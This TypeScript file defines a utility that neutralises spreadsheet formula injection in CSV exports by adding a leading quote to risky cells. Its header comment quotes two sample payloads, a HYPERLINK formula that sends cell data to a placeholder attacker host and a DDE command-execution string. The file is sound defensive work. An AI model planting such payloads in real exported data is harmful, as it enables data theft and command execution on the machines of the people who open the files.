/**
 * CSV / spreadsheet formula-injection neutralization (CWE-1236).
 *
 * Excel, LibreOffice Calc, and Google Sheets interpret a cell whose first
 * character is one of `= + - @` (or a leading TAB/CR that resolves to one of
 * those after trimming) as a FORMULA. A lower-privileged tenant member (e.g. a
 * teacher writing a grade remark) can therefore store
 * `=HYPERLINK("http://evil/?x="&A1,"OK")` or `=cmd|'/c calc'!A1`, which then
 * executes in the spreadsheet client of the admin/principal who exports the
 * data — data exfiltration via HYPERLINK/WEBSERVICE or command execution via
 * DDE on legacy Excel.
 *
 * Mitigation (OWASP guidance): prefix any dangerous leading character with a
 * single quote so the client treats the whole cell as a literal string. The
 * quote is invisible in the displayed value. We do NOT mutate non-string values
 * (numbers/booleans/dates) — those cannot carry a formula payload.
 */

// Some clients strip leading whitespace before evaluating a formula. A leading
// TAB, CR or LF is neutralised even without a following formula operator.
const FORMULA_TRIGGER = /^(?:[\t\r\n]|\s*[=+\-@])/;

/**
 * Neutralize a single value destined for a spreadsheet/CSV cell. Returns the
 * value unchanged unless it is a string beginning with a formula-trigger
 * character, in which case a single quote is prepended.
 */
export function neutralizeSpreadsheetValue<T>(value: T): T | string {
  if (typeof value !== 'string') return value;
  if (FORMULA_TRIGGER.test(value)) {
    return `'${value}`;
  }
  return value;
}
